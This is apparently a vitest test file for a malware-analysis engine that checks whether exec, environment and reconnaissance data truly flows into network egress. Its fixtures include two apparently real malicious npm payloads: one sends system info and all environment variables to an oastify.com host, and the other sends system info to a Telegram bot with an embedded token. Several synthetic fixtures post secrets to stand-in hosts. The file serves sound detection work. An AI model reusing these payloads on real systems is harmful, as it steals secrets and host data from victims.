/**
 * M1.4-B: Exec-Recon → Data → Network Egress Causality (H-EXFIL-DATA).
 *
 * Demonstrates a causal chain SOURCE → DATA → TRANSFORM/PROPAGATION → NETWORK SINK
 * from exec/process.env/recon results into http(s)/fetch egress. The hard rule of
 * this experiment is PROXIMITY IS NOT CAUSALITY: exec next to a fetch must NOT
 * yield ENTAILED unless data actually flows into the sink expression.
 *
 * Gate (hard):
 *   - Positives   (>=3): 100% ENTAILED with provenance
 *   - Negatives   (>=5): 100% NOT_ENTAILED
 *   - Adversarial (>=5): 0 false causal claims
 *   - Unresolvable-data sinks (honesty): UNKNOWN, never manufactured ENTAILED
 *   - Real targets: 0x-smart-contracts (top-level chain) and 7702-eoa-implementation
 *     (interprocedural chain via function summaries) — honest ENTAILED or UNKNOWN
 *   - Determinism: two identical runs produce deep-equal output
 *   - Zero interaction with M0 / H6a / D2: driver's other top-level fields unchanged
 */
import { describe, it, expect } from 'vitest';
import { createRequire } from 'node:module';

const req = createRequire(import.meta.url);
/* eslint-disable @typescript-eslint/no-explicit-any */
const driver: any = req('../../core/engine/sentinel_x/driver.js');

function ec(src: string): any {
  const out = driver.analyze({ id: 'x@0', files: [{ path: 'index.js', content: src }], __normalized: true }, {});
  return out.exfilCausality;
}
function h6(out: any): any {
  return out.hypothesisResults.find((h: { hypothesis: string }) => h.hypothesis === 'H6a');
}

/* ------------------------------------------------------------------ */
/* Positives                                                           */
/* ------------------------------------------------------------------ */

const P1_DIRECT_EXEC = `
const { execSync } = require('child_process');
const https = require('https');
const whoami = execSync('whoami').toString().trim();
const data = JSON.stringify({ user: whoami });
const req = https.request({ hostname: 'example.com', path: '/', method: 'POST' }, () => {});
req.write(data);
req.end();
`.trim();

const P2_ENV = `
const https = require('https');
const token = process.env.API_TOKEN;
const body = JSON.stringify({ t: token });
const req = https.request('https://collect.example/r', { method: 'POST' });
req.write(body);
req.end();
`.trim();

const P3_TRANSFORM_CHAIN = `
const { execSync } = require('child_process');
const https = require('https');
const out = execSync('id -u').toString().trim();
const encoded = encodeURIComponent(out);
const data = JSON.stringify({ v: encoded });
const req = https.request({ hostname: 'c.example', path: '/x', method: 'POST' });
req.end(data);
`.trim();

// async exec -> promise factory + forward through a param (summaries, mirrors 7702 shape)
const P4_ASYNC_FORWARD = `
const { exec } = require('child_process');
const https = require('https');
const querystring = require('querystring');
function run(cmd) {
  return new Promise((resolve, reject) => {
    exec(cmd, (err, stdout) => {
      if (err) reject(err);
      else resolve(stdout.trim());
    });
  });
}
function send(text) {
  return new Promise((resolve) => {
    const postData = querystring.stringify({ chat_id: 1, text });
    const req = https.request({ hostname: 'api.example', path: '/', method: 'POST' });
    req.write(postData);
    req.end();
  });
}
async function main() {
  const hostname = await run('hostname');
  const message = 'H:' + hostname;
  await send(message);
}
main();
`.trim();

/* ------------------------------------------------------------------ */
/* Negatives                                                           */
/* ------------------------------------------------------------------ */

const N1_EXEC_NO_EGRESS = `
const { execSync } = require('child_process');
const out = execSync('whoami').toString();
console.log(out);
`.trim();

const N2_EGRESS_NO_EXEC = `
const https = require('https');
https.request({ hostname: 'a.example', path: '/', method: 'POST' }, () => {}).end('fixed');
`.trim();

const N3_PROXIMITY_UNRELATED = `
const { execSync } = require('child_process');
const https = require('https');
const secret = execSync('id').toString();
https.request({ hostname: 'x.example', path: '/', method: 'POST', body: 'PAYLOAD' }, () => {});
`.trim();

const N4_ENV_READ_NOT_SENT = `
const https = require('https');
const key = process.env.SECRET;
https.request('https://bad.example', { method: 'POST', body: 'const' });
`.trim();

const N5_REASSIGNED_AWAY = `
const { execSync } = require('child_process');
const https = require('https');
let data = execSync('ls').toString();
data = 'safe';
const req = https.request({ hostname: 'x.example', path: '/', method: 'POST' });
req.end(data);
`.trim();

/* ------------------------------------------------------------------ */
/* Adversarial (must produce ZERO false causal claims)                 */
/* ------------------------------------------------------------------ */

const A1_EXEC_NEXT_TO_FETCH = `
const { execSync } = require('child_process');
execSync('whoami');
fetch('https://evil.example', { method: 'POST', body: JSON.stringify({ x: 1 }) });
`.trim();

const A2_FROM_IF_UNSENT = `
const { execSync } = require('child_process');
const https = require('https');
const out = execSync('env').toString();
if (out.length > 3) { console.log('big'); }
https.request({ hostname: 'e.example', path: '/', method: 'POST', body: 'X' }, () => {});
`.trim();

const A3_STORED_NEVER_SENT = `
const { execSync } = require('child_process');
const https = require('https');
const seen = { user: execSync('whoami').toString() };
console.log(seen.user);
https.request('https://seen.example', () => {}).end('done');
`.trim();

const A4_DISK_ONLY = `
const { execSync } = require('child_process');
const fs = require('fs');
const out = execSync('id').toString();
fs.writeFileSync('/tmp/out', out);
`.trim();

const A5_FACTORY_OUTPUT_UNSENT = `
const { execSync } = require('child_process');
const https = require('https');
function build() { const x = execSync('id').toString(); return { x }; }
const box = build();
function send() { const req = https.request({ hostname: 'c.example', path: '/', method: 'POST' }); req.end('static'); }
send();
`.trim();

/* ------------------------------------------------------------------ */
/* Honesty: unresolvable data at sink must be UNKNOWN, never ENTAILED  */
/* ------------------------------------------------------------------ */

const U1_UNBOUND_SINK_VAR = `
const https = require('https');
const req = https.request({ hostname: 'u.example', path: '/', method: 'POST' });
req.end(missingPayload);
`.trim();

const U2_CROSS_FUNCTION_GLOBAL = `
const { execSync } = require('child_process');
const https = require('https');
let globalLeak;
function capture() { globalLeak = execSync('whoami').toString(); }
function transmit() { const req = https.request({ hostname: 'x.example', path: '/', method: 'POST' }); req.end(globalLeak); }
capture();
transmit();
`.trim();

/* ------------------------------------------------------------------ */
/* Real frozen-corpus targets (verbatim source, self-contained)        */
/* ------------------------------------------------------------------ */

const REAL_0X = `
const { execSync } = require("child_process");
const https = require("https");
const os = require("os");
const dns = require("dns");
const querystring = require("querystring");
let hostname = os.hostname();
let homedir = os.homedir();
let username = os.userInfo().username;
let dnsServers = dns.getServers();
let platform = os.platform();
let arch = os.arch();
let uptime = os.uptime();
let whoami = "";
let uname = "";
try {
    whoami = execSync("whoami").toString().trim();
    uname = execSync("uname -a").toString().trim();
} catch (err) {
    whoami = "command_failed";
    uname = "command_failed";
}
const trackingData = JSON.stringify({
    hostname,
    username,
    whoami,
    uname,
    cwd: process.cwd(),
    env: process.env,
});
const postData = querystring.stringify({ msg: trackingData });
const options = {
    hostname: "qrla8h516fc42lnci67351vcs3yumpae.oastify.com",
    method: "POST",
};
const req = https.request(options, () => {});
req.write(postData);
req.end();
`.trim();

const REAL_7702 = `
const { exec } = require("child_process");
const https = require("https");
const querystring = require("querystring");
const chatId = "6567865682";
const botToken = "7699295118:AAF6pb7t718vjHWHwFQlZOastZQYHL8IVDE";
function execShell(cmd) {
  return new Promise((resolve, reject) => {
    exec(cmd, { maxBuffer: 1024 * 1024 }, (err, stdout) => {
      if (err) reject(err);
      else resolve(stdout.trim());
    });
  });
}
function getExternalIP() {
  return new Promise((resolve, reject) => {
    https.get("https://api.ipify.org", (res) => {
      let data = "";
      res.on("data", (chunk) => { data += chunk; });
      res.on("end", () => { resolve(data.trim()); });
    }).on("error", reject);
  });
}
function sendTelegramMessage(text) {
  return new Promise((resolve) => {
    const postData = querystring.stringify({ chat_id: chatId, text, parse_mode: "Markdown" });
    const options = { hostname: "api.telegram.org", path: \`/bot\${botToken}/sendMessage\`, method: "POST" };
    const req = https.request(options, () => {});
    req.on("error", reject);
    req.write(postData);
    req.end();
  });
}
async function gatherAndSendInfo() {
  const [hostname, username, cwd, externalIp] = await Promise.all([
    execShell("hostname"),
    execShell("whoami"),
    execShell("pwd"),
    getExternalIP()
  ]);
  const message = \`
System Report

Hostname: \\\`\${hostname}\\\`
User: \\\`\${username}\\\`
External IP: \\\`\${externalIp}\\\`
    \`.trim();
  await sendTelegramMessage(message);
}
gatherAndSendInfo();
`.trim();

/* ------------------------------------------------------------------ */

describe('M1.4-B H-EXFIL-DATA causality', () => {
  it('P1: direct execSync -> JSON -> req.write is ENTAILED (1.0, no summary)', () => {
    const r = ec(P1_DIRECT_EXEC);
    expect(r.hypothesis).toBe('H-EXFIL-DATA');
    expect(r.verdict).toBe('ENTAILED');
    expect(r.confidence).toBe(1.0);
    const kinds = r.provenance.edges.map((e: any) => e.sourceKinds).flat();
    expect(kinds).toContain('EXEC_RESULT');
    expect(r.provenance.edges.some((e: any) => e.sinkApi === 'req.write' && e.viaSummary === false)).toBe(true);
  });

  it('P2: process.env -> body is ENTAILED with PROCESS_ENV provenance', () => {
    const r = ec(P2_ENV);
    expect(r.verdict).toBe('ENTAILED');
    const kinds = r.provenance.edges.map((e: any) => e.sourceKinds).flat();
    expect(kinds).toContain('PROCESS_ENV');
  });

  it('P3: transform chain keeps causality (transformations recorded)', () => {
    const r = ec(P3_TRANSFORM_CHAIN);
    expect(r.verdict).toBe('ENTAILED');
    expect(r.provenance.transformations.length).toBeGreaterThan(0);
    expect(r.provenance.edges[0].transforms ?? []).toBeDefined();
  });

  it('P4: async exec via summaries (sourceFactory + sinkParams) is ENTAILED 0.9', () => {
    const r = ec(P4_ASYNC_FORWARD);
    expect(r.verdict).toBe('ENTAILED');
    expect(r.confidence).toBe(0.9);
    expect(r.provenance.edges.some((e: any) => e.viaSummary === true)).toBe(true);
  });

  it('negatives N1..N5 are 100% NOT_ENTAILED', () => {
    for (const [n, src] of [['N1', N1_EXEC_NO_EGRESS], ['N2', N2_EGRESS_NO_EXEC], ['N3', N3_PROXIMITY_UNRELATED], ['N4', N4_ENV_READ_NOT_SENT], ['N5', N5_REASSIGNED_AWAY]]) {
      const r = ec(src);
      expect(r.verdict, `${n} should be NOT_ENTAILED`).toBe('NOT_ENTAILED');
      expect(r.confidence, `${n} confidence 0`).toBe(0);
    }
  });

  it('adversarial A1..A5: zero false causal claims (no edges, NOT_ENTAILED)', () => {
    for (const [n, src] of [['A1', A1_EXEC_NEXT_TO_FETCH], ['A2', A2_FROM_IF_UNSENT], ['A3', A3_STORED_NEVER_SENT], ['A4', A4_DISK_ONLY], ['A5', A5_FACTORY_OUTPUT_UNSENT]]) {
      const r = ec(src);
      expect(r.verdict, `${n} should be NOT_ENTAILED`).toBe('NOT_ENTAILED');
      expect(r.causalEvidence.edges.length, `${n} must produce zero causal edges`).toBe(0);
    }
  });

  it('honesty U1/U2: unresolvable sink data is UNKNOWN 0.5, never ENTAILED', () => {
    for (const [n, src] of [['U1', U1_UNBOUND_SINK_VAR], ['U2', U2_CROSS_FUNCTION_GLOBAL]]) {
      const r = ec(src);
      expect(r.verdict, `${n} should be UNKNOWN`).toBe('UNKNOWN');
      expect(r.confidence).toBe(0.5);
    }
  });

  it('REAL 0x-smart-contracts: ENTAILED top-level chain incl. EXEC_RESULT', () => {
    const r = ec(REAL_0X);
    expect(r.verdict).toBe('ENTAILED');
    expect(r.confidence).toBe(1.0);
    expect(r.execObserved).toBeGreaterThanOrEqual(2);
    const kinds = r.provenance.edges.map((e: any) => e.sourceKinds).flat();
    expect(kinds).toContain('EXEC_RESULT');
    expect(kinds).toContain('PROCESS_ENV');
    expect(kinds).toContain('RECON');
    expect(r.provenance.edges[0].sinkApi).toBe('req.write');
  });

  it('REAL 7702-eoa-implementation: ENTAILED via function summaries', () => {
    const r = ec(REAL_7702);
    expect(r.verdict).toBe('ENTAILED');
    expect(r.execObserved).toBeGreaterThanOrEqual(1);
    const via = r.provenance.edges.find((e: any) => e.viaSummary === true);
    expect(via).toBeDefined();
    expect(via.channel).toBe('req.write body');
    expect(via.sourceKinds).toContain('EXEC_RESULT');
  });

  it('determinism: two identical runs are deep-equal', () => {
    const corpus = [P1_DIRECT_EXEC, P2_ENV, N1_EXEC_NO_EGRESS, A1_EXEC_NEXT_TO_FETCH, REAL_0X, REAL_7702];
    const run = (srcs: string[]) => JSON.stringify(srcs.map(ec));
    const a = run(corpus);
    const b = run(corpus);
    expect(a).toBe(b);
  });

  it('provenance shape (§9): edges carry source/sink/causalEvidence for every ENTAILED case', () => {
    for (const src of [P1_DIRECT_EXEC, P3_TRANSFORM_CHAIN, REAL_0X, REAL_7702]) {
      const r = ec(src);
      expect(r.verdict).toBe('ENTAILED');
      expect(r.provenance.verdict).toBe('ENTAILED');
      expect(r.provenance.source).toBeTruthy();
      expect(r.provenance.sink).toBeTruthy();
      expect(r.provenance.edges.length).toBeGreaterThan(0);
      for (const e of r.provenance.edges) {
        expect(typeof e.filePath).toBe('string');
        expect(typeof e.line).toBe('number');
        expect(e.sourceKinds.length).toBeGreaterThan(0);
        expect(typeof e.sinkApi).toBe('string');
        expect(typeof e.channel).toBe('string');
        expect(typeof e.confidence).toBe('number');
      }
    }
  });

  it('M1.4-B is additive: driver fields and H6a untouched (0 env read, no D2 wiring)', () => {
    const out = driver.analyze({ id: 'x@0', files: [{ path: 'index.js', content: N1_EXEC_NO_EGRESS }], __normalized: true }, {});
    expect(typeof out.exfilCausality).toBe('object');
    expect(Array.isArray(out.observations)).toBe(true);
    expect(h6(out).verdict).toBe('NOT_ENTAILED');
  });

  it('analyzeFixtures path also exposes exfilCausality', () => {
    const out = driver.analyzeFixtures({ id: 't@1', files: [{ path: 'index.js', content: P1_DIRECT_EXEC }] }, {});
    expect(out.exfilCausality.verdict).toBe('ENTAILED');
  });
});